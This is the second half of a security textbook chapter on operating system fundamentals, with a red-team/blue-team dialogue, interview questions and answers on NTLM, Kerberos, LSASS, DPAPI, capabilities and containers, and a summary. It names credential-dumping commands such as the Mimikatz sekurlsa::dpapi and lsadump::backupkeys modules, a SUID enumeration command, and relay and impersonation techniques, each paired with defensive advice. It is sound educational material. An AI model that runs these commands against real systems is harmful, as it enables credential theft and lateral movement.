**Alex:** And from an offensive perspective, this is the gift that keeps giving. As long as any machine on the network responds to NTLM authentication, Responder and NTLM relay attacks work. I can sit on a network, spoof LLMNR and NBT-NS resolution for non-existent hostnames, capture Net-NTLMv2 challenges from machines trying to authenticate to things that don't exist, and relay them to servers with SMB signing disabled. In a typical enterprise network, I can go from initial access to multiple lateral movement paths within an hour using just NTLM relay. Without even touching Kerberos.

**Jordan:** The SMB signing situation is particularly frustrating. If SMB signing is required on all hosts, NTLM relay to SMB is broken — the relay can't produce a valid signature because it doesn't have the session key. But enabling required SMB signing breaks legacy file servers, certain backup software, some NAS appliances. The organizational friction is enormous. You end up with a tiered approach where signing is required for domain controllers (non-negotiable), required for servers where possible, but not required for workstations because it breaks too many things.

**Alex:** I'll add that even NTLMv2 — the "secure" version — is attackable. It's not susceptible to precomputed attacks due to the challenge, but it IS susceptible to offline dictionary/brute-force attacks. The NTLMv2 response is HMAC-MD5, and a modern GPU can compute billions of HMAC-MD5s per second. If a user's password is in the rockyou wordlist or follows a common pattern, it will be cracked. I crack NTLMv2 hashes regularly in engagements. The real problem is that even when you know NTLM is weak, switching to Kerberos everywhere requires maintaining a healthy AD environment, which many organizations struggle with.

**Jordan:** The enterprise path we've taken is: audit and block NTLM where possible (starting with authentication to domain controllers), enable Protected Users security group for privileged accounts (which disables NTLM among other things), monitor for NTLM authentication events on DCs (Event ID 4776), and alert on NTLM authentication from privileged account SIDs. Perfect? No. Better than nothing? Significantly.

---

**Exchange 5: Things That Actually Surprised Them**

**Alex:** The thing that genuinely surprised me early in my red team career was how often privilege escalation doesn't require any exploit at all. I thought I would be constantly writing exploits. The reality is that misconfigurations account for the vast majority of privilege escalations in real environments. Writable service binary paths. World-writable directories in PATH ahead of system directories. Cron jobs running as root that call scripts the attacker can write to. SUID binaries that were installed for a reason and never removed. The "hacking" is just `find / -perm -4000 2>/dev/null` followed by checking GTFOBins.

**Jordan:** What surprised me from the defense side is how much signal exists and how little of it gets acted on. Windows Security event logs, if you turn on the right audit policies, will log every process creation with full command line (Event ID 4688). They'll log every LSASS access attempt (if you enable process access auditing). They'll log every PowerShell script block (Event ID 4104). The signal is there. The problem is volume — a busy domain controller generates millions of events per day — and the organizational will to actually act on alerts. The bottleneck isn't detection capability; it's response capacity.

**Alex:** The Windows process relationship thing keeps surprising me. Defenders write rules looking for `cmd.exe` as a child of `winword.exe` (macro malware indicator). So attackers start using `powershell.exe`. Defenders block unsigned PowerShell. Attackers use WMIC. Defenders block WMIC. Attackers use certutil, or mshta, or regsvr32, or rundll32. The arms race is essentially a cataloging exercise of every Windows binary that can download or execute arbitrary code. The list is enormous. LOLBAS (Living Off the Land Binaries And Scripts) has hundreds of entries. You can't blocklist your way out of this.

**Jordan:** The thing that keeps me up at night is the supply chain angle combined with kernel-level trust. An attacker who compromises a driver signing certificate — or a vendor who has legitimate kernel access, like an antivirus vendor — can deploy code to millions of machines that the OS will trust unconditionally. CrowdStrike's 2024 incident (though not malicious) showed what a trusted kernel module can do when it has a bug. Imagine a malicious actor with that level of access. All the endpoint controls we build are bypassed by definition because the attacker IS the endpoint control.

**Alex:** My biggest learning from red team work is that humans are consistently the weakest link in ways that technology can't fully address. The most elegant technical attack path I've found is often irrelevant because someone in IT left an admin share open, or a developer committed credentials to a public repository, or a helpdesk person reset a password after a convincing phone call. The OS fundamentals we've discussed in this chapter are critical. But an attacker often doesn't need to touch any of it if they can just ask nicely for the keys.

**Jordan:** And my biggest learning from building defenses is that visibility beats prevention. You will be compromised. The organizations that recover quickly and limit damage are the ones that can answer "what happened, when, on which systems, and what was accessed?" The organizations that fail catastrophically are the ones that only find out they were compromised months later from a third party, and have no logs to answer the fundamental questions. Endpoint security is important, but comprehensive logging — process creation, network connections, file system changes, authentication events — is the foundation that makes everything else possible.

**Alex:** One last technical thing that always trips defenders up: the difference between an exploit and an attack chain. We never chain exploits in practice. We chain legitimate behaviors. Macros are legitimate. PowerShell is legitimate. WMI is legitimate. SMB shares are legitimate. Kerberos authentication is legitimate. Active Directory queries are legitimate. Every individual step in a sophisticated attack uses features that were designed into the OS and cannot simply be removed. What makes it malicious is the combination and the intent, not any individual action.

**Jordan:** Which is why behavior-based detection is so hard and context is everything. A command like `Invoke-WebRequest` to download something is completely normal for a developer's workstation. It is extremely suspicious from a domain controller. The same signal means something completely different depending on where it occurs. Building that contextual awareness — knowing the baseline for each system type, each user role, each time of day — is the actual hard problem in enterprise security. It's not a technical problem; it's an information management and organizational problem.

**Alex:** Which brings us full circle to why OS fundamentals matter so much. You cannot write accurate behavioral detection rules without understanding what normal OS behavior looks like. You cannot investigate an incident without being able to read `/proc/[pid]/maps` or understand Windows access token relationships. You cannot design security controls without understanding what the kernel actually enforces vs what can be bypassed. The foundation is always the OS.

---

## 🎯 Top 10 Interview Questions with Full Answers

---

### Question 1: What is the difference between DAC and MAC?

**DAC (Discretionary Access Control)** and **MAC (Mandatory Access Control)** represent two fundamentally different philosophies for controlling access to resources.

In DAC, the **owner of a resource decides who can access it**. This is what standard Unix file permissions implement. Alice creates a file, Alice is the owner, Alice can grant Bob read access by running `chmod o+r file` or by using ACLs. Alice can even grant Bob write access or the ability to read it as root. The key characteristic is "discretion" — the owner has discretion over access. Windows NTFS permissions work the same way: the owner of a file can grant or revoke permissions for any user.

DAC's security weakness is that it requires every user to make correct access control decisions. If Alice accidentally makes a sensitive file world-readable, or if Alice's account is compromised, the DAC model offers no further protection. Root (or SYSTEM) bypasses DAC entirely — root can read any file regardless of permissions.

In MAC, access decisions are **made by policy, not by resource owners**. Even the owner of a file cannot grant access that violates the policy. Even root cannot access resources that the MAC policy prohibits. SELinux and AppArmor implement MAC on Linux. Windows uses Mandatory Integrity Control (MIC) with integrity levels as a form of MAC.

In SELinux, every process has a type (like `httpd_t`) and every file has a type (like `shadow_t`). The policy specifies which process types can access which file types. Apache running as `httpd_t` cannot read `/etc/shadow` labeled `shadow_t` even if the file permissions would allow it, and even if Apache is running as root.

For security interviews: **DAC = resource owner controls access, can be overridden by admin**. **MAC = policy controls access, cannot be overridden even by admin**. The practical implication: MAC limits what can go wrong when accounts are compromised. An attacker who compromises a web server account and escalates to root is still limited by MAC policy — they cannot access files or systems outside the web server's policy domain.

Defensive implications: DAC is what you configure day-to-day (file permissions, ACLs). MAC is the backstop that limits damage when DAC is configured incorrectly or when accounts are compromised. Defense-in-depth means having both.

---

### Question 2: Explain how token impersonation works in Windows

**Token impersonation** is a Windows mechanism that allows a server process to act on behalf of a client by temporarily adopting the client's security context.

When a client connects to a server (via named pipe, COM, RPC, etc.), the client can allow the server to impersonate them. The server calls `ImpersonateNamedPipeClient()`, `ImpersonateLoggedOnUser()`, or a similar API. This creates an **impersonation token** in the server's thread, representing the client's identity. While impersonating, the server thread's access to resources is checked against the client's identity, not the server's own identity.

The impersonation levels control how far the impersonation extends: `SecurityImpersonation` allows the server to impersonate the client on the local machine, while `SecurityDelegation` allows impersonating the client on remote machines (requires Kerberos delegation).

From an attacker's perspective, token impersonation is powerful because service accounts (IIS AppPools, SQL Server service accounts, etc.) frequently have `SeImpersonatePrivilege`. This privilege was designed to allow exactly this pattern — a service impersonating its clients. The problem is that an attacker who compromises the service account can abuse `SeImpersonatePrivilege` to impersonate any token they can get the system to send them, including SYSTEM.

The "Potato" family of exploits (RottenPotato, JuicyPotato, RoguePotato, PrintSpoofer, GodPotato) all leverage `SeImpersonatePrivilege`. The attack creates a fake COM server or uses Windows printing services to trick the SYSTEM account into authenticating to an attacker-controlled endpoint. When SYSTEM authenticates, the attacker captures the authentication attempt as a token and impersonates it, yielding SYSTEM privileges.

For defense: monitor for unusual impersonation events in the Windows Security log. Consider removing `SeImpersonatePrivilege` from service accounts that don't need it (though this may break functionality). Virtualization-based security can limit the blast radius since token impersonation doesn't help if credentials aren't present in memory.

The critical interview insight: `SeImpersonatePrivilege` is so commonly exploitable that any user account with this privilege on a Windows system should be treated as effectively equivalent to SYSTEM from a security standpoint.

---

### Question 3: What are Linux capabilities and why are they important for security?

**Linux capabilities** are a mechanism for breaking the binary root/non-root privilege model into approximately 40 distinct, granular privileges that can be granted independently.

Before capabilities, Unix had two privilege levels: root (UID 0), which could do anything, and everyone else, who was severely limited. Any program that needed to do anything privileged had to either run as root (dangerous) or be SUID root (also dangerous but scoped). Capabilities allow a process to have exactly the privileges it needs and nothing more, following the principle of least privilege.

Each process has three capability sets: **permitted** (the maximum capabilities the process can assert), **effective** (the capabilities currently in use), and **inheritable** (capabilities that can be passed through exec). Executables can also have file capabilities stored as extended attributes.

For security: a process with `CAP_NET_BIND_SERVICE` can bind to ports below 1024 (like HTTP port 80) without being root. A process with `CAP_NET_RAW` can use raw sockets for ICMP operations. A process with `CAP_DAC_OVERRIDE` can bypass file permission checks. Breaking these privileges apart means a web server can bind to port 80 without having full root access.

The security risk is that certain capabilities are dangerous and should never be granted to untrusted processes. `CAP_SYS_ADMIN` is particularly dangerous — it covers a huge range of operations including mounting filesystems, changing namespaces, and more, effectively approaching full root. `CAP_SYS_MODULE` allows loading kernel modules, which means loading a rootkit. `CAP_SETUID` allows changing to any user, including root.

For containers: Docker drops many capabilities by default but retains some dangerous ones. A container with `CAP_SYS_PTRACE` can potentially inject into other containers' processes. A container with `CAP_NET_ADMIN` can modify host network rules if not properly namespaced.

For privilege escalation: finding an executable file with dangerous capabilities set (`getcap /usr/bin/python3` returning `cap_dac_override+ep`) is immediately exploitable. An attacker can use that binary to read `/etc/shadow`, overwrite system files, or perform other privileged operations without ever having a root shell.

---

### Question 4: How does NTLM authentication work and what are its weaknesses?

**NTLM (NT LAN Manager)** is Microsoft's legacy challenge-response authentication protocol. It operates in three messages: Negotiate, Challenge, and Authenticate.

The client sends a Negotiate message announcing its capabilities. The server responds with a Challenge message containing a random 8-byte nonce. The client takes the NT hash of the user's password and computes a response based on that hash and the challenge. In NTLMv1, this involves DES operations; in NTLMv2, it uses HMAC-MD5 with additional data including a client-generated nonce and timestamp. The client sends this response to the server, which validates it — either locally (comparing against its stored NT hash) or by forwarding to a domain controller.

**Weakness 1: Pass-the-Hash.** The NT hash (not the plaintext password) is what NTLM uses in its computation. An attacker who obtains the NT hash can authenticate as that user without ever knowing the plaintext. This fundamentally breaks the password model — the hash IS the credential.

**Weakness 2: No salt in NT hashes.** The NT hash is simply MD4(UTF-16LE(password)) with no random salt. This means every user with the same password has the same NT hash, precomputed tables are possible, and fast cracking is trivial on modern hardware (billions of hashes per second on GPUs).

**Weakness 3: NTLM relay.** When a client tries to authenticate to an attacker-controlled server, the attacker can relay that authentication attempt to a real server. The attacker doesn't need to know the password or hash — they just forward the authentication messages. If the target server has SMB signing disabled, the relay succeeds and the attacker gets access as the victim user.

**Weakness 4: Offline cracking of Net-NTLMv2.** The NTLMv2 challenge-response can be captured (with Responder, MITM tools) and cracked offline with hashcat. The challenge is public, so the captured response reveals the password via dictionary attacks.

**Weakness 5: No mutual authentication by default.** NTLMv1/v2 don't authenticate the server to the client, only the client to the server. This enables MITM attacks.

For defense: disable NTLMv1, require NTLMv2 minimum, enforce SMB signing everywhere possible, monitor for NTLM authentication events (Event ID 4776 on DCs), consider restricting NTLM via Group Policy for high-value systems, and enable Credential Guard to prevent Pass-the-Hash on modern Windows.

---

### Question 5: What is seccomp and how does it improve container security?

**seccomp (secure computing mode)** is a Linux kernel facility that allows a process to install a filter defining which system calls it is permitted to make. Attempts to make disallowed syscalls result in the process being killed with SIGSYS or receiving an error, depending on the filter action.

There are two seccomp modes. Strict mode allows only `read`, `write`, `exit`, and `sigreturn` — extremely restrictive, used for compute-only workloads. Filter mode (seccomp-BPF) uses Berkeley Packet Filter programs that inspect syscall numbers and arguments at the kernel level before the syscall executes.

For container security, seccomp addresses a critical gap: containers share the host kernel. Even with proper namespace isolation, if a container can make arbitrary syscalls, it can attempt to exploit kernel vulnerabilities through any exploitable syscall path. A container that cannot call `mount`, `ptrace`, `kexec_load`, `create_module`, or `perf_event_open` cannot exploit vulnerabilities in those subsystems.

Docker's default seccomp profile blocks approximately 50 syscalls including: `kexec_load` (replace kernel), `create_module` (load kernel module), `ptrace` (debug/inject into processes), `reboot` (restart system), `swapon/swapoff` (manage swap), and others. This meaningfully reduces the kernel attack surface available to a compromised container.

The security improvement is multiplicative: even if a vulnerability exists in a blocked syscall path, a container with seccomp cannot reach it. Chrome uses seccomp to sandbox renderer processes — a browser exploit that achieves renderer code execution is still limited to the syscalls Chrome's filter permits, which does not include exec, making post-exploitation much harder.

The limitation: seccomp only blocks syscalls, not the kernel code paths reachable through allowed syscalls. A vulnerability in the `sendmsg` implementation (which must be allowed for network communication) is still reachable from a container even with seccomp. Seccomp is defense in depth, not a complete defense.

For interview: seccomp is a kernel-enforced allowlist of system calls. It reduces attack surface by preventing containers from calling kernel functions they don't need. It's most effective when combined with namespace isolation, dropped capabilities, and a minimal base image (fewer binaries available for LOLBAS-style attacks inside the container).

---

### Question 6: Explain the Windows security model from process creation to file access

When Windows creates a process, the security story begins at authentication. At login, the Local Security Authority Subsystem (LSASS) validates credentials and creates a **logon session**. The Security Reference Monitor (SRM) creates an **access token** containing the user's SID, group SIDs, privilege list, and integrity level. This token is associated with the logon session.

When a process is created (via `CreateProcess`), it receives a **primary token** — either inherited from the parent process or explicitly specified (for services, which use their configured service account's token). Every thread in the process runs under this token by default, but threads can assume **impersonation tokens** to act as different users temporarily.

When the process tries to open a file, the I/O Manager receives the request and passes it to the Security Reference Monitor. The SRM performs an **access check**:

Step 1 — The SRM retrieves the process's **access token** (effective identity: user SID, groups, privileges, integrity level).

Step 2 — The SRM retrieves the file's **security descriptor**, which contains the DACL (Discretionary Access Control List). The DACL is a list of ACEs (Access Control Entries), each specifying a SID and what access is allowed or denied.

Step 3 — The SRM evaluates ACEs in order. Explicit DENY ACEs are checked first. Then ALLOW ACEs are checked. The SRM collects the permissions granted by all ALLOW ACEs whose SID matches the token's user SID or any of the group SIDs.

Step 4 — Mandatory Integrity Control (MIC) check. If the file has an integrity label higher than the process's integrity label (e.g., the process is Medium integrity trying to write a High integrity file), access is denied regardless of the DACL.

Step 5 — If the access check passes, the I/O Manager opens the file object and returns a handle. The handle has the granted access rights embedded — you cannot escalate handle permissions after opening.

Step 6 — When the process reads or writes, it uses the handle. The I/O Manager routes through the appropriate file system driver (NTFS, FAT32, etc.), which handles the actual disk I/O via the storage driver stack.

Throughout this process, all access decisions are logged (if auditing is enabled) with the user SID, the object, the requested access, and whether it was granted or denied. This audit trail is the foundation of forensic investigation.

---

### Question 7: What is DPAPI and how can it be abused?

**DPAPI (Data Protection API)** is a Windows OS service that provides transparent encryption tied to the user's identity or the machine's identity. Applications call `CryptProtectData()` to encrypt data and `CryptUnprotectData()` to decrypt it, without managing keys themselves.

The key hierarchy works like this: the user's password (plus some additional entropy) is processed through PBKDF2 to derive a PreKey. The PreKey, combined with a GUID and salt, derives a **Master Key** (64 bytes). This Master Key is encrypted and stored in `%APPDATA%\Microsoft\Protect\[UserSID]\[GUID]`. The Master Key itself encrypts **Data Blobs**, which are the actual encrypted data items created by applications.

Applications that rely on DPAPI include: Google Chrome and Microsoft Edge (saved passwords, payment info, cookies, auth tokens), Internet Explorer and legacy Edge, Windows Credential Manager (saved network credentials), Wi-Fi password storage (accessible via `netsh wlan show profiles key=clear` if admin), certificate private key storage (for user certificates), Outlook's saved email credentials, and Remote Desktop Connection saved passwords.

**How DPAPI can be abused:**

**Local account abuse:** An attacker who has access to the user's session (code execution as that user) can call `CryptUnprotectData` directly. The OS transparently decrypts everything without requiring any additional credentials. Mimikatz's `dpapi::chrome /unprotect` and similar commands do exactly this.

**Offline abuse with password:** If an attacker has the user's password and their profile directory (from a compromised machine or backup), they can derive the Master Key and decrypt all blobs offline with tools like Mimikatz or `dpapi.py` from impacket.

**LSASS-based abuse:** When a user is logged in, LSASS holds the decrypted Master Key in memory (cached for performance). Mimikatz's `sekurlsa::dpapi` command extracts these cached Master Keys from LSASS memory, then all blobs can be decrypted without knowing the user's password.

**Domain backup key abuse:** In a domain environment, DPAPI Master Keys are escrowed to the domain controller under the Domain DPAPI Backup Key. Any domain administrator can retrieve this backup key with `lsadump::backupkeys` in Mimikatz. With the backup key, ALL domain users' DPAPI-protected data on ALL machines can be decrypted without any user passwords. This is catastrophic if the DC is compromised.

For defense: protect LSASS (Credential Guard helps here), monitor for unusual DPAPI-related API calls, protect your domain controllers aggressively (their compromise means all DPAPI secrets across the domain are compromised), and consider whether applications storing secrets in DPAPI is appropriate for your threat model.

---

### Question 8: Why is LSASS the most targeted process in Windows environments?

**LSASS (Local Security Authority Subsystem Service)** is the central clearing house for all authentication activity on a Windows machine. Because every authentication — local login, network authentication, RDP session — flows through LSASS, it accumulates credentials for all users who have authenticated.

The specific contents of LSASS memory that attackers seek include: NT hashes (the password hash for every user who has logged in since last reboot), Kerberos TGTs and service tickets (which can be injected into an attacker's session for Pass-the-Ticket attacks), WDigest credentials (on systems where WDigest is enabled — this means cleartext plaintext passwords stored in memory for Windows SSO compatibility), DPAPI Master Keys (allowing decryption of all DPAPI-protected secrets for logged-in users), and LSA secrets (including service account passwords and cached domain credentials).

The reason LSASS accumulates all of this is by design: Windows needs to be able to perform SSO (single sign-on). Once you authenticate to the domain at login, you should be able to access file servers, Exchange, SharePoint, and other services without re-entering your password. The way Windows enables this is by keeping your credentials (or credential derivatives) available in LSASS memory so they can be used for network authentication transparently.

Mimikatz demonstrated in 2012 (and subsequent years) that these credentials were trivially extractable from LSASS memory by any process with `SeDebugPrivilege`. Since then, Microsoft has implemented several mitigations: disabling WDigest by default, introducing Credential Guard (which moves the most sensitive credentials into a VBS-protected enclave), implementing Protected Process Light (PPL) for LSASS, and improving memory protection.

LSASS is also important beyond just credential dumping. It processes every authentication attempt, which means a vulnerability in LSASS is a pre-authentication remote code execution vulnerability against every Windows machine listening for NTLM or Kerberos authentication. MS08-067 (Conficker's vulnerability) targeted the Server service, but LSASS vulnerabilities would be similarly catastrophic.

For defenders: enable Credential Guard on all supported hardware, enable LSA Protection (RunAsPPL), monitor for process access to LSASS with suspicious access masks (specifically `PROCESS_VM_READ` and `PROCESS_VM_WRITE` on the LSASS process from non-whitelisted tools), and implement just-in-time privileged access to limit how many privileged accounts have recently authenticated on any given machine.

---

### Question 9: How do Linux namespaces enable container isolation, and what are their limits?

**Linux namespaces** create isolated views of OS resources for groups of processes. Each namespace type provides a different kind of isolation. Together, they form the foundation of container isolation in Docker, Kubernetes, and other container runtimes.

The **PID namespace** gives a container its own process ID space. The first process in a new PID namespace is PID 1 within that namespace. Processes inside cannot see or send signals to processes outside the namespace. This prevents a container from listing or killing host processes, and prevents the host from being disrupted by a process inside a container (though the host can see container processes with their actual PIDs).

The **Network namespace** gives the container its own network stack: separate network interfaces, routing tables, iptables rules, and port space. A container can bind to port 80 without conflicting with anything on the host or other containers. The host creates a `veth` (virtual Ethernet) pair to connect the container's network namespace to the host.

The **Mount namespace** gives the container its own filesystem mount table. Docker creates a new root filesystem (from the container image) and mounts it as the container's root. The container cannot see host mounts. Files written inside the container go to the container's filesystem layer, not the host filesystem (unless volumes are explicitly mounted).

The **UTS namespace** allows the container to have its own hostname and domain name.

The **IPC namespace** isolates System V IPC objects (shared memory segments, semaphores, message queues). Containers cannot access each other's shared memory.

**The fundamental limits:**

Namespaces provide **visibility isolation** but not **access isolation** in the traditional security sense. The critical limitation is that all containers and the host share a single kernel. A kernel vulnerability can be exploited from within a namespace — the syscall interface, while filtered by seccomp, still represents a large attack surface.

Without **User namespaces**, UID 0 inside the container is the same physical root as UID 0 on the host. If the container has a way to interact with host resources (mounted volumes, host network, privileged capabilities), root inside is root outside. With user namespaces, UID 0 inside maps to an unprivileged UID outside, significantly limiting the impact of container compromise.

Other limits: `--privileged` containers get nearly all capabilities and can escape via `mount`, `nsenter`, and other mechanisms. Mounted `/var/run/docker.sock` allows the container to create new privileged containers, escaping isolation. `CAP_SYS_ADMIN` is particularly dangerous and enables numerous escape paths.

---

### Question 10: What is Kerberos and how does it differ from NTLM?

**Kerberos** is a network authentication protocol based on symmetric key cryptography and a trusted third party (the Key Distribution Center, KDC). It was developed at MIT (Kerberos v5, RFC 4120) and is the default authentication protocol in Active Directory environments.

The fundamental difference in design philosophy: NTLM is a **two-party protocol** (client and server only), while Kerberos is a **three-party protocol** (client, server, and a trusted KDC). In NTLM, the server must validate the response by either checking it locally or asking a domain controller inline — this means every NTLM authentication puts load on the domain controller and creates an opportunity for the DC to be a MITM. In Kerberos, the client obtains tickets from the KDC and presents them directly to services — the service validates the ticket cryptographically without contacting the KDC again.

**Kerberos authentication process:** The client authenticates to the KDC's Authentication Service (AS) using their password (pre-authentication). The AS returns a Ticket-Granting Ticket (TGT), encrypted with the `krbtgt` account's key. When the client wants to access a service, it presents the TGT to the KDC's Ticket-Granting Service (TGS) and requests a service ticket for a specific SPN. The TGS returns a service ticket encrypted with the service account's key. The client presents this service ticket to the actual service. The service decrypts it with its own key, extracts the client's identity, and grants or denies access.

**Kerberos advantages over NTLM:** Mutual authentication (the service ticket proves the server's identity too, preventing server spoofing). Better scalability (services validate tickets locally without DC involvement). Support for delegation (clients can authorize servers to act on their behalf to other services). The protocol itself doesn't expose password hashes to network-level attackers.

**Kerberos weaknesses in practice:** Kerberoasting allows any authenticated domain user to request service tickets for any SPN and attempt offline cracking of the service account's password. Golden Ticket attacks forge TGTs using the `krbtgt` hash, granting unlimited access until the `krbtgt` password is rotated twice. Silver Ticket attacks forge service tickets for specific services using that service's account hash. AS-REP Roasting targets accounts that don't require pre-authentication — their AS-REP contains material encrypted with their password, crackable offline. Pass-the-Ticket attacks steal and reuse existing tickets from LSASS memory.

Both protocols have fundamental weaknesses: NTLM because of its design (no mutual auth, hash equality to password), Kerberos because of implementation realities (ticket material in LSASS, offline crackable service tickets, forgeable tickets with key material). The right answer for defense is to protect the key material (Credential Guard, PPL), monitor for anomalous Kerberos activity (ticket requests at unusual hours, tickets for unusual SPNs, RC4 encryption where AES is expected), and follow privileged account hygiene to minimize the value of any single compromised credential.

---

## Summary and Key Takeaways

Operating system fundamentals are not background knowledge for security professionals — they are the core of the discipline. Every attack and every defense discussed in this chapter relies on specific OS-level mechanisms:

- **The kernel/user boundary** is the most important security boundary in computing. Everything passes through it, and controlling it means controlling the machine.
- **Syscalls** are the enforcement point where security policy meets actual execution. Understanding them enables both exploitation (finding paths to bypass restrictions) and defense (filtering, monitoring, auditing).
- **Process isolation** via virtual address spaces is powerful but not absolute — shared resources (kernel, sockets, pipes, shared memory) create crossing points that can be exploited.
- **Linux's layered defense model** (permissions + capabilities + seccomp + namespaces + SELinux/AppArmor) requires attackers to defeat multiple independent controls. Defenders should implement as many layers as practical.
- **Windows authentication** (NTLM and Kerberos) has fundamental design trade-offs that create well-known attack vectors. LSASS is the treasure chest; protecting it is a top priority.
- **Credentials at rest** are protected by hashing (Linux shadow) or token-based approaches (Windows), but both can be compromised through implementation weaknesses (no salt in NT hashes, plaintext in LSASS, DPAPI escrowed to DC).

The next chapter will build on these fundamentals to cover network protocols and attacks — the path by which single-machine compromises become multi-system intrusions.

---

*End of Chapter 2: Operating System Fundamentals for Security*

*Next: Chapter 3 — Network Protocols and Attack Techniques*
